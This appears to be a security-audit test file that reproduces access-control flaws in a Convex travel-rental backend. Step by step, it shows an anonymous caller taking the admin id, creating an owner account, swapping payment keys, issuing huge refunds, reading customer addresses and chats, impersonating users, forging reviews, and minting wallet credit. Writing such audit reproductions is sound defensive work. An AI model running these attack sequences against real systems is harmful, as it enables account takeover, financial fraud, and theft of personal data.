/**
 * TEMPORARY security-audit reproduction (deleted before the audit finishes).
 *
 * Threat model: an ANONYMOUS caller who has only the deployment URL + a Convex
 * client. Every attack step below goes through the PUBLIC `api.*` surface with no
 * session token. `t.run` / `internal.*` are used ONLY to seed and to assert the
 * resulting database state — never to obtain something the attacker needs.
 */
import { convexTest } from "convex-test";
import { describe, expect, test } from "vitest";
import schema from "./schema";
import { api, internal } from "./_generated/api";

const modules = import.meta.glob(["./**/*.ts", "!./**/*.test.ts"]);

async function seeded() {
  const t = convexTest(schema, modules);
  await t.mutation(internal.seed.run, {});
  return t;
}

describe("AUDIT anon-1: anonymous caller becomes tenant admin/owner", () => {
  test("getDemoAdmin leaks the admin _id, which is the only credential requireActor checks", async () => {
    const t = await seeded();

    // 1. No credentials: a public query hands over the admin's user id (+ email).
    const admin: any = await t.query(api.admin.getDemoAdmin, {});
    expect(admin._id).toBeTruthy();
    expect(admin.email).toBe("demo.admin@travelrescue.app");
    const A = admin._id;

    // 2. RBAC-"guarded" read: every account in the tenant with e-mail addresses.
    const users: any[] = await t.query(api.admin.listUsers, { actorUserId: A });
    expect(users.length).toBe(8);
    expect(users.map((u) => u.email)).toContain("demo.customer@travelrescue.app");

    // 3. Mint a brand-new OWNER (superadmin) account and log in as it.
    const created: any = await t.mutation(api.admin.createUser, {
      actorUserId: A, email: "mallory@evil.test", name: "Mallory", roles: ["owner"],
    });
    expect(created.ok).toBe(true);
    const session: any = await t.mutation(api.auth.signInWithEmail, { email: "mallory@evil.test" });
    expect(session.user.roles).toEqual(["owner"]);
    const me: any = await t.query(api.auth.currentUser, { token: session.token });
    expect(me.permissions).toContain("*");

    // 4. Replace the payment provider credentials and flip the tenant to LIVE mode.
    await t.mutation(api.admin.setIntegration, {
      actorUserId: A, service: "lemonsqueezy", enabled: true, mode: "live",
      publicKey: "pk_attacker", secret: "sk_attacker_controlled",
    });
    const list: any[] = await t.query(api.admin.listReservations, {});
    const life: any = await t.query(api.payments.lifecycle, { reservationId: list[0]._id });
    expect(life.mode).toBe("live"); // money ops for the tenant now route "live" with the attacker's key

    // 5. Issue an arbitrary refund against somebody's reservation (unbounded amount).
    const refund: any = await t.mutation(api.admin.refundReservation, {
      actorUserId: A, reservationId: list[0]._id, amountMinor: 99_999_999,
    });
    expect(refund.ok).toBe(true);
    expect(refund.amountMinor).toBe(99_999_999);

    // 6. Deface the white-label theme that all three apps load at boot.
    await t.mutation(api.admin.updateTheme, { actorUserId: A, theme: { logos: { wordmarkUrl: "https://evil.test/logo.png" } } });
    const theme: any = await t.query(api.tenants.getTheme, {});
    expect(theme.theme.logos.wordmarkUrl).toBe("https://evil.test/logo.png");

    // 7. Non-repudiation is gone: the audit trail attributes all of it to "Demo Admin".
    const audit: any[] = await t.query(api.admin.listAuditLogs, { actorUserId: A });
    const actions = audit.map((a) => `${a.action}:${a.actorName}`);
    expect(actions).toContain("user.create:Demo Admin");
    expect(actions).toContain("integration.set:Demo Admin");
    expect(actions).toContain("reservation.refund:Demo Admin");
    expect(actions).toContain("theme.update:Demo Admin");

    // No session was ever created for the admin identity that "did" all this.
    const adminSessions = await t.run(async (ctx: any) =>
      (await ctx.db.query("sessions").collect()).filter((s: any) => s.userId === A).length,
    );
    expect(adminSessions).toBe(0);
  });

  test("getDemoAdmin / getDemo* are NOT limited to demo users: they return the first REAL account with the role", async () => {
    const t = convexTest(schema, modules);
    // A production-shaped tenant: no demo users at all, one real owner+admin, one real customer.
    await t.run(async (ctx: any) => {
      const tenantId = await ctx.db.insert("tenants", {
        name: "Acme Rescue", slug: "rebound", brandMode: "whitelabel", defaultLocale: "en", supportedLocales: ["en"],
        defaultCurrency: "EUR", featureFlags: {}, fulfillmentModes: ["spot_pickup"],
        paymentConfig: { activeProvider: "stripe", merchantOfRecord: false, subscriptionsEnabled: false, discountCodesEnabled: false, referralsEnabled: false, fraudPreventionEnabled: false },
        enabledCountries: ["PT"], status: "active",
      });
      const base = { tenantId, emailVerified: true, phoneVerified: false, authProviders: ["google"], locale: "en", marketingOptIn: false, walletCreditMinor: 0, pushTokens: [], createdAt: Date.now() };
      await ctx.db.insert("users", { ...base, roles: ["owner", "admin"], name: "Real Owner", email: "ceo@acme.test", referralCode: "X1" });
      await ctx.db.insert("users", { ...base, roles: ["customer"], name: "Real Customer", email: "jane@private.test", phone: "+351911111111", referralCode: "X2", walletCreditMinor: 4200 });
    });

    const admin: any = await t.query(api.admin.getDemoAdmin, {});
    expect(admin.email).toBe("ceo@acme.test"); // real owner's id + e-mail to an anonymous caller
    const cust: any = await t.query(api.users.getDemoCustomer, {});
    expect(cust.email).toBe("jane@private.test");
    expect(cust.walletCreditMinor).toBe(4200);
    expect(cust.isDemo).toBe(false);

    // "One-tap demo" sign-in hands out a real 30-day session for the real owner, no proof of anything.
    const s: any = await t.mutation(api.auth.signInDemo, { role: "owner" });
    expect(s.user.email).toBe("ceo@acme.test");
    expect(s.token).toMatch(/^sess_/);
    // ...which is the credential the GDPR endpoints trust.
    const dump: any = await t.query(api.privacy.exportMyData, { token: s.token });
    expect(dump.user.email).toBe("ceo@acme.test");
  });
});

describe("AUDIT anon-2: anonymous bulk read of customer PII / operational data", () => {
  test("reservations, delivery addresses, chat, notifications, seal numbers, ledgers — no token, no actor", async () => {
    const t = await seeded();

    // Every reservation in the tenant (customer names, totals) — no arguments at all.
    const list: any[] = await t.query(api.admin.listReservations, {});
    expect(list.length).toBe(6);
    expect(list.every((r) => r.customerName === "Demo Traveller")).toBe(true);

    // Full raw reservation document + payment ledger by id (ids come from the call above).
    const active = list.find((r) => r.status === "active")!;
    const full: any = await t.query(api.admin.getReservation, { reservationId: active._id });
    expect(full.userId).toBeTruthy(); // the victim's user id (= their "credential" everywhere else)
    expect(full.qrCode).toBe("RES-LIS-ACTV");
    expect(full.payments.length).toBeGreaterThan(0);
    expect(full.deliveryAddressId).toBeTruthy();
    const victimId = full.userId;

    // Home/hotel address + coordinates of customers awaiting delivery.
    const q: any[] = await t.query(api.partner.queue, {});
    expect(q.map((j) => j.addressFormatted)).toContain("Rua Augusta 100, 1100-053 Lisboa");
    expect(q[0].destination).toEqual({ lat: expect.any(Number), lng: expect.any(Number) });
    expect(q.map((j) => j.qrCode)).toContain("RES-LIS-CONF");
    const legs: any[] = await t.query(api.driver.legQueue, {});
    expect(legs.map((l) => l.addressFormatted)).toContain("Rua Augusta 100, 1100-053 Lisboa");
    const track: any = await t.query(api.reservations.tracking, { reservationId: active._id });
    expect(track.addressFormatted).toBe("Rua Augusta 100, 1100-053 Lisboa");

    // Private chat between the customer and the agent.
    const chat: any = await t.query(api.chat.byReservation, { reservationId: active._id });
    expect(chat.messages.length).toBe(2);
    expect(typeof chat.messages[0].body).toBe("string");

    // Any user's inbox, bookings (with pickup QR), wallet + referral code, by user id.
    const inbox: any = await t.query(api.notifications.listForUser, { userId: victimId });
    expect(inbox.items.length).toBeGreaterThan(0);
    const bookings: any[] = await t.query(api.reservations.listForUser, { userId: victimId });
    expect(bookings.length).toBe(6);
    expect(bookings.some((b) => b.qrCode === "RES-LIS-ACTV")).toBe(true);
    const ref: any = await t.query(api.referral.myReferral, { userId: victimId });
    expect(ref.walletCreditMinor).toBe(500);

    // Tamper-evident seal numbers (the dispense/receive check values) for the whole tenant.
    const custody: any[] = await t.query(api.fulfilment.custodyAudit, {});
    expect(custody.map((c) => c.sealNumberSeen)).toContain("SEED-OUT-9");
    const agent: any = await t.query(api.users.getDemoAgent, {});
    const work: any = await t.query(api.fulfilment.nodeWork, { agentId: agent._id });
    expect(work.toDispense[0].outboundSeal).toBe("SEED-SEAL-0");

    // Money: tenant revenue/deposits, per-reservation payout ledger, provider earnings + profile.
    const overview: any = await t.query(api.admin.overview, {});
    expect(overview.revenueByCurrency.length).toBeGreaterThan(0);
    expect(overview.counts.users).toBe(8);
    const completed = list.find((r) => r.status === "completed")!;
    const payoutRows: any[] = await t.query(api.payouts.listForReservation, { reservationId: completed._id });
    expect(payoutRows.length).toBeGreaterThan(0);
    const driver: any = await t.query(api.users.getDemoDriver, {});
    const earn: any = await t.query(api.driver.earnings, { driverId: driver._id });
    expect(earn).toHaveProperty("byCurrency");
    const prof: any = await t.query(api.partner.myProfile, { agentId: agent._id });
    expect(prof.providerProfile.homeNodeId).toBeTruthy();

    // Cross-tenant platform metrics with no token (OPS_METRICS_TOKEN unset = open).
    const snap: any = await t.query(api.metrics.opsSnapshot, {});
    expect(snap.tenants[0].gmvMinor).toBeGreaterThan(0);
  });
});

describe("AUDIT anon-3: anonymous writes on behalf of a victim", () => {
  test("book with the victim's wallet, cancel their booking, speak as them in chat, mark their inbox read, change their avatar", async () => {
    const t = await seeded();
    const list: any[] = await t.query(api.admin.listReservations, {});
    const confirmed = list.find((r) => r.status === "confirmed")!;
    const active = list.find((r) => r.status === "active")!;
    const victimId = ((await t.query(api.admin.getReservation, { reservationId: confirmed._id })) as any).userId;
    const wallet = () => t.run(async (ctx: any) => (await ctx.db.get(victimId)).walletCreditMinor);

    // (a) Create a "paid + confirmed" reservation as the victim, burning their wallet credit.
    const tiers: any[] = await t.query(api.catalogue.listTiers, {});
    expect(await wallet()).toBe(500);
    const booked: any = await t.mutation(api.reservations.createReservation, {
      userId: victimId, tierId: tiers[0]._id, startAt: Date.now(), endAt: Date.now() + 86_400_000,
      fulfillmentMode: "delivery", applyCredit: true,
    });
    expect(booked.reservationId).toBeTruthy();
    expect(await wallet()).toBe(0);

    // (b) Cancel the victim's existing booking by simply claiming to be them.
    const cancelled: any = await t.mutation(api.reservations.cancel, { actorUserId: victimId, reservationId: confirmed._id });
    expect(cancelled.ok).toBe(true);
    const after: any = await t.query(api.admin.getReservation, { reservationId: confirmed._id });
    expect(after.status).toBe("cancelled");
    expect(after.payments.some((p: any) => p.type === "refund")).toBe(true);

    // (c) Post into the private chat as the customer.
    await t.mutation(api.chat.send, { actorUserId: victimId, reservationId: active._id, body: "Please leave the kit with the man at the door." });
    const chat: any = await t.query(api.chat.byReservation, { reservationId: active._id });
    expect(chat.messages.at(-1).body).toContain("man at the door");
    expect(chat.messages.at(-1).senderUserId).toBe(victimId);

    // (d) Inbox + avatar tampering.
    const marked: any = await t.mutation(api.notifications.markAllRead, { userId: victimId });
    expect(marked.marked).toBeGreaterThan(0);
    const storageId = await t.run(async (ctx: any) => ctx.storage.store(new Blob(["x"], { type: "text/html" })));
    await t.mutation(api.users.setAvatar, { userId: victimId, storageId });
    expect(((await t.query(api.users.getDemoCustomer, {})) as any).avatarStorageId).toBe(storageId);
    // and anyone can mint upload URLs (no auth, no size/type policy).
    expect(typeof (await t.mutation(api.storage.generateUploadUrl, {}))).toBe("string");
  });

  test("third party silences a reservation chat with safety.block, and deletes a victim's own block with safety.unblock", async () => {
    const t = await seeded();
    const list: any[] = await t.query(api.admin.listReservations, {});
    const active = list.find((r) => r.status === "active")!;
    const full: any = await t.query(api.admin.getReservation, { reservationId: active._id });
    const customerId = full.userId;
    const chat0: any = await t.query(api.chat.byReservation, { reservationId: active._id });
    const otherParty = chat0.messages.map((m: any) => m.senderUserId).find((id: string) => id !== customerId);
    expect(otherParty).toBeTruthy();

    // Chat works before.
    await t.mutation(api.chat.send, { actorUserId: customerId, reservationId: active._id, body: "hello" });
    // Attacker (not a party) inserts a block "from" the customer against the agent.
    await t.mutation(api.safety.block, { actorUserId: customerId, targetUserId: otherParty });
    await expect(t.mutation(api.chat.send, { actorUserId: otherParty, reservationId: active._id, body: "on my way" })).rejects.toThrow(/BLOCKED/);
    await expect(t.mutation(api.chat.send, { actorUserId: customerId, reservationId: active._id, body: "where are you?" })).rejects.toThrow(/BLOCKED/);
    // ...and anyone can read who a user has blocked, or lift a genuine block.
    const blocks: any[] = await t.query(api.safety.myBlocks, { actorUserId: customerId });
    expect(blocks.length).toBe(1);
    await t.mutation(api.safety.unblock, { actorUserId: customerId, targetUserId: otherParty });
    expect(((await t.query(api.safety.myBlocks, { actorUserId: customerId })) as any[]).length).toBe(0);
  });

  test("ratings: anonymous forged reviews under any user's name; count inflation; low-volume averages are drivable", async () => {
    const t = await seeded();
    const regions: any[] = await t.query(api.regions.list, {});
    const all: any[] = await t.query(api.spots.nearby, { regionId: regions[0]._id, limit: 100 });
    const anyUser: any = await t.query(api.users.getDemoCustomer, {});
    const log: string[] = [];

    // (1) High-volume spot: forged reviews (author = victim, never booked there), unlimited, no dedupe.
    const big = [...all].sort((a, b) => b.ratingCount - a.ratingCount)[0];
    const b0: any = await t.query(api.spots.get, { spotId: big._id });
    for (let i = 0; i < 200; i++) {
      await t.mutation(api.reviews.create, { userId: anyUser._id, subjectType: "spot", subjectId: big._id, stars: 1, text: "SCAM - they stole my deposit" });
    }
    const b1: any = await t.query(api.spots.get, { spotId: big._id });
    expect(b1.ratingCount).toBe(b0.ratingCount + 200);
    expect(b1.reviews.length).toBe(10);
    expect(b1.reviews.every((r: any) => r.text === "SCAM - they stole my deposit" && r.authorName === "Demo Traveller")).toBe(true);
    log.push(`big spot "${big.name}": avg ${b0.ratingAvg}->${b1.ratingAvg}, count ${b0.ratingCount}->${b1.ratingCount}, public review list fully replaced by forged text`);

    // (2) Low-volume spot (<80 ratings): the stored average itself is dragged down.
    const small = [...all].sort((a, b) => a.ratingCount - b.ratingCount)[0];
    const s0: any = await t.query(api.spots.get, { spotId: small._id });
    for (let i = 0; i < 50; i++) {
      await t.mutation(api.reviews.create, { userId: anyUser._id, subjectType: "spot", subjectId: small._id, stars: 1 });
    }
    const s1: any = await t.query(api.spots.get, { spotId: small._id });
    expect(s1.ratingAvg).toBeLessThan(s0.ratingAvg);
    log.push(`small spot "${small.name}": avg ${s0.ratingAvg}->${s1.ratingAvg}, count ${s0.ratingCount}->${s1.ratingCount}`);

    // (3) Table confusion: subjectType "spot" + a NODE id patches the node's rating
    //     (a freshly-created node starts at 5.0 / 0 ratings -> one call sets it to 1.0).
    const admin: any = await t.query(api.admin.getDemoAdmin, {});
    const made: any = await t.mutation(api.nodes.create, {
      actorUserId: admin._id, name: "New Partner Shop", type: "shop", trustTier: "sealed_only", roles: ["dispense_point"],
      serviceRegionId: regions[0]._id, geo: { lat: 38.72, lng: -9.14 }, addressFormatted: "Rua X 1",
    });
    await t.mutation(api.reviews.create, { userId: anyUser._id, subjectType: "spot", subjectId: made.nodeId, stars: 1 });
    const node: any = await t.query(api.nodes.get, { nodeId: made.nodeId });
    expect(node.ratingAvg).toBe(1);
    expect(node.ratingCount).toBe(1);
    log.push(`new node: avg 5->${node.ratingAvg} after ONE forged review`);

    // (4) Side finding (integrity, not authz): the aggregate is re-rounded to 1 decimal on every
    //     write, so once a subject has ~80+ ratings NO review can move it any more.
    expect(b1.ratingAvg).toBe(b0.ratingAvg);
    console.log("[audit ratings]\n  " + log.join("\n  "));
  });
});

describe("AUDIT anon-4: money can be minted from the public API", () => {
  test("ugc.requestShare takes the reward amount from the client; recordShare pays it into the wallet", async () => {
    const t = await seeded();
    const list: any[] = await t.query(api.admin.listReservations, {});
    // Any reservation with no prior share prompt; it does not even have to be completed.
    const target = list.find((r) => r.status === "confirmed")!;
    const ownerId = ((await t.query(api.admin.getReservation, { reservationId: target._id })) as any).userId;
    const wallet = () => t.run(async (ctx: any) => (await ctx.db.get(ownerId)).walletCreditMinor);
    const before = await wallet();

    const prompt: any = await t.mutation(api.ugc.requestShare, { reservationId: target._id, rewardMinor: 100_000_000 });
    expect(prompt.rewardMinor).toBe(100_000_000);
    const rec: any = await t.mutation(api.ugc.recordShare, { actorUserId: ownerId, reservationId: target._id, text: "x" });
    expect(rec.rewardMinor).toBe(100_000_000);
    expect(await wallet()).toBe(before + 100_000_000); // +EUR 1,000,000.00 of spendable credit

    // The credit is real purchasing power: the next booking is free.
    const tiers: any[] = await t.query(api.catalogue.listTiers, {});
    const luxury = tiers[tiers.length - 1];
    const booked: any = await t.mutation(api.reservations.createReservation, {
      userId: ownerId, tierId: luxury._id, startAt: Date.now(), endAt: Date.now() + 14 * 86_400_000,
      fulfillmentMode: "delivery", applyCredit: true,
    });
    expect(booked.totalMinor).toBe(0);
  });

  test("tipDriver: forged 'paid' payouts of any size to a driver the attacker chose", async () => {
    const t = await seeded();
    const victim: any = await t.query(api.users.getDemoCustomer, {});
    const driver: any = await t.query(api.users.getDemoDriver, {}); // stands in for the attacker's own driver account
    const tiers: any[] = await t.query(api.catalogue.listTiers, {});
    const before: any = await t.query(api.driver.earnings, { driverId: driver._id });

    const booked: any = await t.mutation(api.reservations.createReservation, {
      userId: victim._id, tierId: tiers[0]._id, startAt: Date.now(), endAt: Date.now() + 86_400_000,
      fulfillmentMode: "delivery", deliveryDriverId: driver._id,
    });
    const tip: any = await t.mutation(api.reservations.tipDriver, { userId: victim._id, reservationId: booked.reservationId, amountMinor: 50_000_000 });
    expect(tip.tipMinor).toBe(50_000_000);

    const after: any = await t.query(api.driver.earnings, { driverId: driver._id });
    expect(after.tipsMinor).toBe(before.tipsMinor + 50_000_000);
    const row = await t.run(async (ctx: any) =>
      (await ctx.db.query("payouts").collect()).find((p: any) => p.payeeRole === "tip" && p.amountMinor === 50_000_000),
    );
    expect(row.status).toBe("paid");
    expect(row.payeeUserId).toBe(driver._id);
  });
});

describe("AUDIT anon-5: fail-open defaults", () => {
  test("opsSnapshot is open unless OPS_METRICS_TOKEN is set; an unknown tenant slug silently resolves to another tenant", async () => {
    const t = await seeded();
    // Open by default.
    const open: any = await t.query(api.metrics.opsSnapshot, {});
    expect(open.tenants.length).toBe(1);
    // Gate only exists when the env var is configured on the deployment.
    process.env.OPS_METRICS_TOKEN = "s3cret";
    try {
      await expect(t.query(api.metrics.opsSnapshot, {})).rejects.toThrow(/UNAUTHORIZED/);
      await expect(t.query(api.metrics.opsSnapshot, { token: "wrong" })).rejects.toThrow(/UNAUTHORIZED/);
      expect(((await t.query(api.metrics.opsSnapshot, { token: "s3cret" })) as any).tenants.length).toBe(1);
    } finally {
      delete process.env.OPS_METRICS_TOKEN;
    }

    // Tenant resolution: a slug that does not exist is served the default/first tenant.
    const cur: any = await t.query(api.tenants.getCurrent, { slug: "tenant-that-does-not-exist" });
    expect(cur.slug).toBe("rebound");
    const s: any = await t.mutation(api.auth.signInWithEmail, { email: "demo.admin@travelrescue.app", slug: "some-other-brand" });
    expect(s.user.roles).toContain("admin");
  });
});
